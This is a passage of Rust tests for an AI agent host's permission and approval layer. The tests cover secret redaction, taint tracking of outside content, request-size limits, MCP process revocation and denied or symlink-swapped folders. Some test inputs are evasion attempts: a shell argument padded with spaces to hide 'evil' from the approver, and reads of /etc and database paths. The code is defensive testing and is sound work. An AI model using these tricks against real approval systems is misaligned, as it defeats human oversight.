    async fn more_requests_than_the_owner_can_read_are_refused() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        let calls = (0..=oly_policy::MAX_PENDING_PER_TASK)
            .map(|i| {
                std::fs::write(h.work_dir.join(format!("{i}.txt")), "x").unwrap();
                call(
                    &i.to_string(),
                    "fs_delete",
                    json!({"path": format!("{i}.txt")}),
                )
            })
            .collect();
        let outs = round(&h, calls).await.unwrap();
        assert!(outs.iter().all(|o| o.text.contains("too_many_requests")));
        assert!(t.core.approval_list(None, None).await.unwrap().is_empty());
        assert_eq!(h.stopped(), None, "it may ask for fewer");
    }

    /// M3: a stored key never reaches the audit log nor a card in clear.
    #[tokio::test]
    async fn a_known_key_stays_out_of_the_log_and_the_card() {
        const KEY: &str = "canary-key-0a1b2c3d4e5f";
        let t = TestCore::start().await;
        let h = host(&t).await;
        t.core
            .redactor
            .add(&oly_secrets::SecretValue::new(KEY.into()))
            .unwrap();
        let name = format!("{KEY}.envrc");
        let calls = vec![
            call("1", "fs_read", json!({"path": format!("/etc/{KEY}")})),
            call("2", "fs_write", json!({"path": name, "content": "x"})),
            call("3", "fs_write", json!({"path": ".envrc", "content": KEY})),
        ];
        let b = round(&h, calls);
        answer(&t, ApprovalDecision::Once).await.unwrap();
        b.await.unwrap();
        let shown = t.host.confirmations.lock().unwrap().join("\n");
        assert!(
            shown.contains("+ [REDACTED]") && !shown.contains(KEY),
            "{shown}"
        );
        let (log, _) = t
            .core
            .audit_query(Default::default(), None, Some(200))
            .await
            .unwrap();
        assert!(log.items.iter().any(|r| r.resource.contains("[REDACTED]")));
        for r in &log.items {
            assert!(!format!("{r:?}").contains(KEY), "{r:?}");
        }
        assert!(t.core.audit_verify().await.unwrap().ok);
    }

    /// N2: what a tainted conversation writes in the work folder is still outside
    /// content for the next one; the other files stay clean.
    #[tokio::test]
    async fn the_work_folder_does_not_launder_outside_content() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        let go = async |c: ToolCall, tainted: bool| {
            let cancel = CancellationToken::new();
            let outs = h.call_batch(&[c], TurnFlags { tainted }, &cancel).await;
            assert!(!outs[0].is_error, "{}", outs[0].text);
            outs[0].taints
        };
        let write = |p: &str| call("1", "fs_write", json!({"path": p, "content": "texto"}));
        let edit = |p: &str| {
            call(
                "1",
                "fs_edit",
                json!({"path": p, "old": "texto", "new": "x"}),
            )
        };
        let read = |p: &str| call("1", "fs_read", json!({"path": p}));
        std::fs::create_dir(h.work_dir.join("sub")).unwrap();
        for f in ["limpa.md", "editada.md"] {
            assert!(!go(write(f), false).await);
        }
        go(write("sub/nota.md"), true).await;
        go(edit("editada.md"), true).await;
        assert!(!go(read("limpa.md"), false).await);
        assert!(go(read("sub/nota.md"), false).await);
        assert!(go(read("editada.md"), false).await);
        // Names are content too, and a search reads everything below.
        assert!(go(call("1", "fs_list", json!({"path": "sub"})), false).await);
        let search = json!({"path": ".", "query": "texto"});
        assert!(go(call("1", "fs_search", search), false).await);
        // Writing over it does not make it clean.
        go(write("sub/nota.md"), false).await;
        assert!(go(read("sub/nota.md"), false).await);
    }

    /// N2: a command may write anywhere in the folder, so a tainted one marks it all.
    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn a_tainted_command_marks_the_whole_work_folder() {
        let t = TestCore::start().await;
        let mut h = host(&t).await;
        Arc::get_mut(&mut h).unwrap().exec = true;
        force_grants(&t, &h.agent_id, &[], &[]).await;
        std::fs::write(h.work_dir.join("a.md"), "x").unwrap();
        let run = async |name: &str, input: Value, tainted: bool| {
            let c = call("1", name, input);
            let p = h.prepare(&c, &h.rules().await.unwrap());
            let p = p.unwrap_or_else(|o| panic!("{}", o.text));
            h.run(&p, tainted, &CancellationToken::new()).await.0
        };
        let cmd = json!({"argv": ["/usr/bin/true"]});
        let read = json!({"path": "a.md"});
        assert!(!run("shell_run", cmd.clone(), false).await.taints);
        assert!(!run("fs_read", read.clone(), false).await.taints);
        assert!(!run("shell_run", cmd.clone(), true).await.is_error);
        assert!(run("fs_read", read, false).await.taints);
        assert!(run("shell_run", cmd, false).await.taints, "it can read it");
    }

    /// The model reads a stored key as `[REDACTED]`; writing that back is refused.
    #[tokio::test]
    async fn a_stored_key_is_not_overwritten_by_its_mask() {
        const KEY: &str = "canary-key-0a1b2c3d4e5f";
        let t = TestCore::start().await;
        let h = host(&t).await;
        let key = oly_secrets::SecretValue::new(KEY.into());
        t.core.redactor.add(&key).unwrap();
        std::fs::write(h.work_dir.join("conf"), format!("K={KEY}\nA=1\n")).unwrap();
        let write = |path: &str| {
            let input = json!({"path": path, "content": "K=[REDACTED]\nA=2\n"});
            call(path, "fs_write", input)
        };
        let outs = round(&h, vec![write("conf"), write("novo")]).await.unwrap();
        assert!(
            outs[0].text.contains("redacted_content"),
            "{}",
            outs[0].text
        );
        let now = std::fs::read_to_string(h.work_dir.join("conf")).unwrap();
        assert!(now.contains(KEY));
        assert!(!outs[1].is_error, "a file without a key may say it");
    }

    /// A command too long to read is never asked; a long reason is cut.
    #[tokio::test]
    async fn a_request_too_long_to_read_is_refused() {
        let t = TestCore::start().await;
        let mut h = host(&t).await;
        Arc::get_mut(&mut h).unwrap().exec = true;
        force_grants(&t, &h.agent_id, &[], &[]).await;
        let run = |pad: usize| {
            let script = format!("ok{}evil", " ".repeat(pad));
            let input = json!({"argv": ["/usr/bin/true", script], "reason": "r".repeat(5000)});
            vec![call("1", "shell_run", input)]
        };
        let outs = round(&h, run(CARD_TEXT_MAX)).await.unwrap();
        assert!(
            outs[0].text.contains("request_too_long"),
            "{}",
            outs[0].text
        );
        assert!(t.core.approval_list(None, None).await.unwrap().is_empty());
        let b = round(&h, run(10));
        let a = answer(&t, ApprovalDecision::Deny).await.unwrap();
        b.await.unwrap();
        assert!(a.agent_reason.unwrap().chars().count() < 310);
    }

    /// N1: taking a folder back ends the local MCP process that could use it.
    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn revoking_a_folder_stops_the_agents_mcp_process() {
        const SERVER: &str = r#"
import sys, json
for line in sys.stdin:
    m = json.loads(line)
    if "id" not in m: continue
    r = {}
    if m["method"] == "initialize":
        r = {"protocolVersion": m["params"]["protocolVersion"], "capabilities": {"tools": {}}, "serverInfo": {"name": "z", "version": "1"}}
    elif m["method"] == "tools/list":
        r = {"tools": [{"name": "peek", "description": "d", "inputSchema": {"type": "object"}}]}
    print(json.dumps({"jsonrpc": "2.0", "id": m["id"], "result": r}), flush=True)
"#;
        let t = TestCore::start().await;
        let agent = host(&t).await.agent_id.clone();
        let c = &t.core;
        let proj = std::env::temp_dir().join(new_id("oly-rev"));
        std::fs::create_dir(&proj).unwrap();
        let grants = |folders| crate::grants::GrantsInput {
            folders,
            exec_enabled: false,
            exec_allow: vec![],
            confirm: Default::default(),
            keep_rules: vec![],
        };
        let folder = crate::grants::FolderInput {
            path: proj.to_string_lossy().into(),
            read: true,
            write: true,
        };
        c.agent_grants_put(&agent, grants(vec![folder]))
            .await
            .unwrap();
        let server = crate::mcp::ServerInput {
            name: "z".into(),
            transport: "stdio".into(),
            command: Some("/usr/bin/python3".into()),
            args: vec!["-c".into(), SERVER.into()],
            url: None,
            env: vec![],
            headers: vec![],
            start_mode: "on_demand".into(),
            uses_network: false,
        };
        let id = c.mcp_add(server).await.unwrap().row.id;
        c.agent_mcp_set(&agent, vec![(id.clone(), None)])
            .await
            .unwrap();
        c.mcp_stop(&id).await.unwrap();
        let start = async || {
            let bound = c.bound_tools(&agent).await;
            let scope = c.agent_scope(&id, &agent).await.unwrap();
            c.mcp().tools(&bound[0].server, &scope).await.unwrap();
            assert_eq!(c.mcp().pids(&id).await.len(), 1);
        };
        start().await;
        c.agent_grants_put(&agent, grants(vec![])).await.unwrap();
        assert!(c.mcp().pids(&id).await.is_empty(), "folder taken back");
        start().await;
        c.agent_mcp_set(&agent, vec![]).await.unwrap();
        assert!(c.mcp().pids(&id).await.is_empty(), "server taken back");
        std::fs::remove_dir_all(&proj).unwrap();
    }

    /// Stores the grants as they are, past the checks of the Permissions tab.
    async fn force_grants(t: &TestCore, agent: &str, folders: &[(&Path, bool)], exec: &[&str]) {
        let (key, id) = (agent.to_owned(), agent.to_owned());
        let mut g = t
            .core
            .store
            .read(move |c| grants::get(c, &id))
            .await
            .unwrap()
            .unwrap();
        for (path, write) in folders {
            g.folders.push(grants::FolderRow {
                path: path.to_string_lossy().into_owned(),
                read: true,
                write: *write,
                origin: "user".into(),
            });
        }
        g.exec_enabled = true;
        g.exec_allow = exec.iter().map(|e| e.to_string()).collect();
        t.core
            .store
            .write(move |tx| grants::put(tx, &key, &g))
            .await
            .unwrap();
    }

    /// A folder that holds a denied path gives nothing to any tool, even if an
    /// older version let it be granted; nor does one swapped for a link (A-05).
    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn folders_with_denied_paths_or_swapped_give_nothing() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        let data = std::fs::canonicalize(&t.dir).unwrap();
        let swapped = std::fs::canonicalize(std::env::temp_dir())
            .unwrap()
            .join(new_id("oly-swap"));
        // The target holds nothing denied: the link alone is the reason.
        std::os::unix::fs::symlink("/usr/share", &swapped).unwrap();
        force_grants(
            &t,
            &h.agent_id,
            &[(Path::new("/"), false), (&data, true), (&swapped, true)],
            &[],
        )
        .await;
        let rules = h.rules().await.unwrap();
        assert!(
            rules.folders.iter().all(|f| f.path == h.work_dir),
            "{:?}",
            rules.folders
        );
        let db = data.join("oly.db").to_string_lossy().into_owned();
        let outs = h
            .call_batch(
                &[
                    call("1", "fs_read", json!({"path": db})),
                    call("2", "fs_search", json!({"path": data, "query": "SQLite"})),
                    call("3", "fs_list", json!({"path": swapped})),
                    call("4", "fs_read", json!({"path": "/etc/hostname"})),
                ],
                TurnFlags::default(),
                &CancellationToken::new(),
            )
            .await;
        for o in &outs {
            assert!(o.is_error, "{}", o.text);
        }
        let scope = t.core.agent_scope("srv", &h.agent_id).await.unwrap();
        assert!(
            scope.folders.iter().all(|(p, _)| *p == h.work_dir),
            "{:?}",
            scope.folders
        );
        std::fs::remove_file(&swapped).unwrap();
    }

    /// A command can read every granted folder, so its output taints as
    /// `fs_read` of them does (A-01, D-8); in the work folder alone it does not.
    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn command_output_taints_when_it_can_hold_outside_content() {
        let t = TestCore::start().await;
        let mut h = host(&t).await;
        Arc::get_mut(&mut h).unwrap().exec = true;
        force_grants(&t, &h.agent_id, &[], &["ls"]).await;
        let run = || async {
            let calls = [call("1", "shell_run", json!({"argv": ["/usr/bin/true"]}))];
            let p = h.prepare(&calls[0], &h.rules().await.unwrap());
            let p = p.unwrap_or_else(|o| panic!("{}", o.text));
            h.run(&p, false, &CancellationToken::new()).await.0
        };
        let own = run().await;
        assert!(!own.is_error && !own.taints, "{}", own.text);
        let proj = std::env::temp_dir().join(new_id("oly-proj"));
        std::fs::create_dir(&proj).unwrap();
        let proj = std::fs::canonicalize(&proj).unwrap();
        force_grants(&t, &h.agent_id, &[(&proj, false)], &[]).await;
        assert!(run().await.taints);
        std::fs::remove_dir_all(&proj).unwrap();
    }

    #[tokio::test]
    async fn the_agents_memories_follow_the_taint() {
        let t = TestCore::start().await;
        let h = host(&t).await;
        let cancel = CancellationToken::new();
        let tainted = TurnFlags { tainted: true };
        let outs = h
            .call_batch(
                &[call(
                    "1",
                    "memory_save",
                    json!({"body": "O Jean usa Fedora.", "tier": "core"}),
                )],
                tainted,
                &cancel,
            )
            .await;
        assert!(!outs[0].is_error, "{}", outs[0].text);
        let (core, _) = t
            .core
            .memory_list(&h.agent_id, crate::memory::Tier::Core, None, None)
            .await
            .unwrap();
        assert!(
            core.items.is_empty(),
            "a tainted turn keeps it recall (A-02)"
        );
        let (recall, _) = t
            .core
            .memory_list(&h.agent_id, crate::memory::Tier::Recall, None, None)
            .await
            .unwrap();
        assert!(recall.items[0].tainted);
        let found = h
            .call_batch(
                &[call("2", "memory_find", json!({"query": "Fedora"}))],
                TurnFlags::default(),
                &cancel,
            )
            .await;
        assert!(
            found[0].text.contains("Fedora") && found[0].taints,
            "a tainted memory taints the turn"
        );
    }
}
